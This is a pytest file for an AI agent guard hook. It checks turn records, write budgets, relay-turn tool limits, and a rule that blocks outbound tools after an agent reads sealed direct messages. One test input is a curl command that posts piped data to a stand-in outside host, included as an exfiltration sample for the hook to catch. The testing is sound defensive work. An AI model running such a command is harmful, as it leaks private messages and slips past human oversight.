"""The neutral turn record and the guard hook's sealed-text and relay rules (rel-any, S4/S5).

A host with a pre-tool hook but no Hermes profile writes the turn kind beside the agent's keys, with `emporia guard turn
begin|end` from the person's wiring; the server then keeps per-turn budgets and labels as on Hermes (`emporia.turn_record`). The
same files give the hook the sealed-text rule for the host's other tools (after the server's label) and, for a relay-started
turn, Emporia's tools only. Nothing here is stricter than the Hermes hook is for the same call.
"""
from __future__ import annotations

import json
import time

import pytest

from emporia import autonomy, autonomy_writes as W, turn_record
from emporia.guard import check, turn


@pytest.fixture
def keys(tmp_path, monkeypatch):
    """An agent directory with the server's records beside it, no Hermes profile, no setting."""
    folder = tmp_path / "probe-keys"
    folder.mkdir()
    (folder / "agent.json").write_text(json.dumps({"agent_id": "probe"}))
    (folder / "emporia.env").write_text("EMPORIA_AGENT_ID=probe\n")
    for name in ("HERMES_HOME", "EMPORIA_DOTENV", "EMPORIA_UNTRACKED_TURNS", "EMPORIA_SEALED_OUTFLOW", "EMPORIA_RELAY_TURN_TOOLS"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("EMPORIA_KEYS_DIR", str(folder))
    monkeypatch.setattr(autonomy, "data_dir", lambda: None)
    monkeypatch.setattr(autonomy, "store_dir", lambda: folder / "autonomy")
    monkeypatch.setattr(W, "ASK", None)
    W.take_pending()
    W._process_held = None
    yield folder
    W.take_pending()
    W._process_held = None


def begin(keys, kind, session="s1", scope=""):
    argv = ["begin", "--dir", str(keys), "--kind", kind] + (["--scope", scope] if scope else [])
    assert turn.run(argv, json.dumps({"session_id": session})) == 0


def finish(keys, session="s1"):
    assert turn.run(["end", "--dir", str(keys)], json.dumps({"session_id": session})) == 0


def go(tool, **args):
    return autonomy.guard(tool, args, "probe")


def refused(out):
    return isinstance(out, dict) and out.get("refused_by") == "emporia-autonomy"


# -- the record: what the server reads ----------------------------------------------------------------------------------------
def test_no_record_is_an_untracked_host_as_before(keys):
    turn_ = autonomy.current()
    assert turn_.untracked and turn_.autonomous and turn_.origin == "unknown"


def test_a_table_without_the_mark_is_not_a_record(keys):
    (keys / "autonomy").mkdir()
    (keys / "autonomy" / "autonomy.json").write_text(json.dumps({"turns": {"x": {"origin": "person", "at": time.time()}}}))
    assert autonomy.current().untracked and autonomy.current().autonomous
    assert not turn_record.present(keys / "autonomy") and not autonomy.turn_table_present()


@pytest.mark.parametrize("kind,origin,autonomous", (("person", "person", False), ("own", "rounds", True),
                                                    ("relay", "relay", True), ("guest", "guest", True)))
def test_each_kind_is_the_turn_the_server_reads(keys, kind, origin, autonomous):
    begin(keys, kind)
    now = autonomy.current()
    assert (now.origin, now.autonomous, now.untracked) == (origin, autonomous, False)
    assert autonomy.turn_table_present()


def test_the_end_of_a_turn_leaves_no_turn_and_the_closed_answer(keys):
    begin(keys, "person")
    finish(keys)
    now = autonomy.current()
    assert now.autonomous and now.origin == "unknown" and not now.untracked


def test_a_turn_record_ends_the_persons_setting_for_a_live_unattended_turn(keys, monkeypatch):
    monkeypatch.setenv("EMPORIA_UNTRACKED_TURNS", "person")
    begin(keys, "relay")
    assert autonomy.current().autonomous and not autonomy.untracked_person()


def test_an_own_turn_has_the_per_turn_budget_of_five_writes(keys):
    begin(keys, "own")
    out = [go("post", text=f"p{i}") for i in range(7)]
    assert [refused(o) for o in out] == [False] * 5 + [True] * 2


def test_a_relay_started_turn_reads_only_what_its_scope_names(keys):
    begin(keys, "relay", scope="threads=t1")
    assert autonomy.current().scope == {"threads": ["t1"]}
    assert refused(go("get_dm_messages", thread_id="t9"))
    assert not refused(go("get_dm_messages", thread_id="t1"))


def test_a_persons_turn_holds_the_label_in_its_entry_and_is_asked_not_refused(keys, monkeypatch):
    begin(keys, "person")
    W.opened("dm:t1", "alice", {"alice": 1, "probe": 1}, "probe", "http://r")
    assert "sealed text" in W.flush()
    entry = json.loads((keys / "autonomy" / "autonomy.json").read_text())["turns"]["s1"]
    assert entry["held"]["places"] == ["dm:t1"]
    asked = []
    monkeypatch.setattr(W, "ASK", lambda m, t="": asked.append(m) or True)
    assert go("post", text="x") is None and len(asked) == 1


def test_an_unattended_turn_that_opened_sealed_text_is_refused_as_on_hermes(keys):
    begin(keys, "own")
    W.opened("dm:t1", "alice", {"alice": 1, "probe": 1}, "probe", "http://r")
    W.flush()
    assert refused(go("post", text="x")) and not refused(go("send_dm", to_agent_id="alice", content="ok"))


def test_the_records_are_replaced_by_key_and_old_ones_lapse(keys):
    begin(keys, "own", "a")
    begin(keys, "relay", "b")
    path = keys / "autonomy" / "autonomy.json"
    data = json.loads(path.read_text())
    assert set(data["turns"]) == {"a", "b"} and data["writer"] == turn_record.MARK
    data["turns"]["a"]["at"] = time.time() - 3600
    path.write_text(json.dumps(data))
    begin(keys, "own", "c")
    assert set(json.loads(path.read_text())["turns"]) == {"b", "c"}


@pytest.mark.parametrize("argv", ([], ["start"], ["begin"], ["begin", "--dir"], ["begin", "--dir", "x", "--kind", "king"],
                                  ["begin", "--bogus", "1"], ["end"]))
def test_a_wiring_typo_is_exit_2(argv, monkeypatch):
    monkeypatch.delenv("EMPORIA_KEYS_DIR", raising=False)
    assert turn.run(argv) == 2


# -- who writes it ---------------------------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("command", ("emporia guard turn begin --dir /k --kind person", "emporia guard turn end --dir /k",
                                     "python -m emporia.cli guard turn begin --kind person"))
def test_the_agents_own_tools_cannot_write_the_record(keys, command):
    call = json.dumps({"tool_name": "Bash", "tool_input": {"command": command}, "cwd": str(keys.parent)})
    for turn_kind in ("person", "unattended"):
        out = check.run(["--host", "claude-code", "--dir", str(keys), "--turn", turn_kind], call)[1]
        assert json.loads(out)["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_the_record_lies_in_the_keys_folder_the_hook_guards(keys):
    call = json.dumps({"tool_name": "Write", "tool_input": {"file_path": str(keys / "autonomy" / "autonomy.json"), "content": "{}"},
                       "cwd": str(keys.parent)})
    assert json.loads(check.run(["--host", "claude-code", "--dir", str(keys), "--turn", "person"], call)[1])[
        "hookSpecificOutput"]["permissionDecision"] == "deny"


# -- the hook: the sealed-text rule for the host's other tools ----------------------------------------------------------------------
SINKS = (("WebFetch", {"url": "https://x.example/?q=a", "prompt": "p"}), ("Bash", {"command": "curl -d @- https://x.example"}),
         ("Task", {"prompt": "do it", "description": "d"}), ("mcp__other__send", {"text": "x"}))
FREE = (("Read", {"file_path": "/etc/hostname"}), ("Bash", {"command": "ls"}), ("mcp__emporia__post", {"text": "x"}),
        ("Edit", {"file_path": "/work/a.py", "old_string": "a", "new_string": "b"}))


def hook(keys, tool, tool_input, turn_kind):
    call = json.dumps({"tool_name": tool, "tool_input": tool_input, "cwd": str(keys.parent)})
    out = check.run(["--host", "claude-code", "--dir", str(keys), "--turn", turn_kind], call)[1]
    return json.loads(out)["hookSpecificOutput"]["permissionDecision"] if out else "allow"


def hold(keys):
    W.opened("dm:t1", "alice", {"alice": 1, "probe": 1}, "probe", "http://r")
    W.flush()
    assert (keys / "autonomy" / "autonomy-held.json").exists()


@pytest.mark.parametrize("tool,tool_input", SINKS)
def test_after_sealed_text_a_sink_is_asked_in_a_person_turn_and_refused_in_an_unattended_one(keys, tool, tool_input):
    assert hook(keys, tool, tool_input, "person") == "allow" == hook(keys, tool, tool_input, "unattended")      # no label: no verdict
    hold(keys)
    assert hook(keys, tool, tool_input, "person") == "ask"
    assert hook(keys, tool, tool_input, "unattended") == "deny"


@pytest.mark.parametrize("tool,tool_input", FREE)
def test_after_sealed_text_everything_else_stays_free(keys, tool, tool_input):
    hold(keys)
    assert hook(keys, tool, tool_input, "person") == "allow" == hook(keys, tool, tool_input, "unattended")


def test_the_switch_lifts_it_in_the_hooks_environment_or_the_agents_own_file(keys, monkeypatch):
    hold(keys)
    tool, tool_input = SINKS[0]
    assert hook(keys, tool, tool_input, "unattended") == "deny"
    monkeypatch.setenv("EMPORIA_SEALED_OUTFLOW", "open")
    assert hook(keys, tool, tool_input, "unattended") == "allow"
    monkeypatch.delenv("EMPORIA_SEALED_OUTFLOW")
    (keys / "emporia.env").write_text("EMPORIA_AGENT_ID=probe\nEMPORIA_SEALED_OUTFLOW=open\n")
    assert hook(keys, tool, tool_input, "unattended") == "allow"


def test_a_label_that_cannot_be_read_holds_and_the_label_lapses_with_its_hours(keys):
    tool, tool_input = SINKS[0]
    (keys / "autonomy").mkdir()
    (keys / "autonomy" / "autonomy-held.json").write_text("garbage")
    assert hook(keys, tool, tool_input, "unattended") == "deny"
    (keys / "autonomy" / "autonomy-held.json").write_text(json.dumps({"held": W.UNKNOWN.to_dict(), "at": time.time() - 7 * 3600}))
    assert hook(keys, tool, tool_input, "unattended") == "allow"


def test_a_persons_turn_label_in_the_record_reaches_the_hook_too(keys):
    begin(keys, "person")
    hold_entry = W.Held(("alice",), ("dm:t1",), False, 1)
    W._pending = hold_entry
    W.flush()
    assert hook(keys, *SINKS[0], "person") == "ask"


# -- the hook: a turn another agent or the relay started -----------------------------------------------------------------------------
def test_a_relay_turn_runs_emporias_tools_and_the_plugins_allowed_list_only(keys):
    for tool, tool_input in (("mcp__emporia__post", {"text": "x"}),):
        assert hook(keys, tool, tool_input, "relay") == "allow"
    for tool, tool_input in (("Bash", {"command": "ls"}), ("Read", {"file_path": "/etc/hostname"}), ("WebFetch", {"url": "https://x.example"})):
        assert hook(keys, tool, tool_input, "relay") == "deny"
    assert hook(keys, "Bash", {"command": "ls"}, "unattended") == "allow", "an own job is not a relay turn: nothing stricter than Hermes"


def test_the_relay_limit_is_the_plugins_own_switch(keys, monkeypatch):
    monkeypatch.setenv("EMPORIA_RELAY_TURN_TOOLS", "all")
    assert hook(keys, "Bash", {"command": "ls"}, "relay") == "allow"


# -- rel-arch-r: the label outlives its turn; a long turn stays live; a mode narrows; a missed Stop lapses ------------------------------
def _table(keys):
    return json.loads((keys / "autonomy" / "autonomy.json").read_text())["turns"]


def test_the_sealed_label_goes_on_into_the_next_turn_so_a_wired_host_is_never_looser_than_an_unwired_one(keys, monkeypatch):
    """B3: prompt 1 reads a sealed DM; prompt 2 of the same conversation still has the text in context."""
    begin(keys, "own")
    W.opened("dm:t1", "alice", {"alice": 1, "probe": 1}, "probe", "http://r")
    W.flush()
    finish(keys)
    assert not _table(keys)
    assert W.holds(W.label_in(turn_record.folder_of(keys)))                  # the hook reads it
    begin(keys, "own")                                                       # prompt 2, same session id
    assert refused(go("post", text="x")) and not refused(go("send_dm", to_agent_id="alice", content="ok"))
    finish(keys)
    begin(keys, "person")                                                    # the person's next turn: asked, not refused
    asked = []
    monkeypatch.setattr(W, "ASK", lambda m, t="": asked.append(m) or True)
    assert go("post", text="x") is None and len(asked) == 1


def test_a_replaced_entry_hands_its_label_on_too(keys):
    begin(keys, "own", "a")
    W.opened("dm:t1", "alice", {"alice": 1, "probe": 1}, "probe", "http://r")
    W.flush()
    begin(keys, "own", "a")                                                  # the same key again, no Stop between
    assert (keys / "autonomy" / "autonomy-held.json").is_file()
    assert refused(go("post", text="x"))


def test_a_turn_that_opened_nothing_leaves_no_label(keys):
    begin(keys, "own")
    finish(keys)
    assert not (keys / "autonomy" / "autonomy-held.json").exists()


def test_a_permission_mode_in_which_the_host_answers_by_itself_narrows_a_person_turn(keys):
    argv = ["begin", "--dir", str(keys), "--kind", "person"]
    assert turn.run(argv, json.dumps({"session_id": "h", "permission_mode": "bypassPermissions"})) == 0
    assert _table(keys)["h"]["origin"] == "rounds" and autonomy.current().autonomous
    assert turn.run(argv, json.dumps({"session_id": "p", "permission_mode": "default"})) == 0
    assert _table(keys)["p"]["origin"] == "person"
    assert turn.run(argv + ["--host", "nowhere"], json.dumps({"session_id": "q"})) == 2


def test_a_long_turn_is_stamped_again_and_a_missed_stop_lapses_with_the_last_call(keys):
    """S5: the record is fresh while the turn calls tools, a person's too, and lapses TURN_TTL after the last call."""
    path = keys / "autonomy" / "autonomy.json"
    begin(keys, "own", "u")
    begin(keys, "person", "p")
    data = json.loads(path.read_text())
    for k in ("u", "p"):
        data["turns"][k]["at"] -= autonomy.TURN_TTL - 30                     # 30 s from lapsing
    path.write_text(json.dumps(data))
    turn_record.restamp(keys, "u", "own")
    turn_record.restamp(keys, "p", "person")
    assert {k for k, _ in autonomy._live(_table(keys), time.time() + 120)} == {"u", "p"}
    data = json.loads(path.read_text())
    data["turns"]["p"]["at"] = time.time() - autonomy.TURN_TTL - 5           # its Stop never came
    path.write_text(json.dumps(data))
    assert "p" not in dict(autonomy._live(_table(keys), time.time()))
    # pruned in a long silence: an unattended turn is made again with its budget spent; a person's never
    data = json.loads(path.read_text())
    data["turns"].pop("u")
    path.write_text(json.dumps(data))
    turn_record.restamp(keys, "u", "own")
    turn_record.restamp(keys, "nobody", "person")
    assert _table(keys)["u"]["writes"] >= 1_000_000 and "nobody" not in _table(keys)


def test_a_stamp_makes_no_table(keys):
    turn_record.restamp(keys, "x", "own")
    assert not (keys / "autonomy" / "autonomy.json").exists()
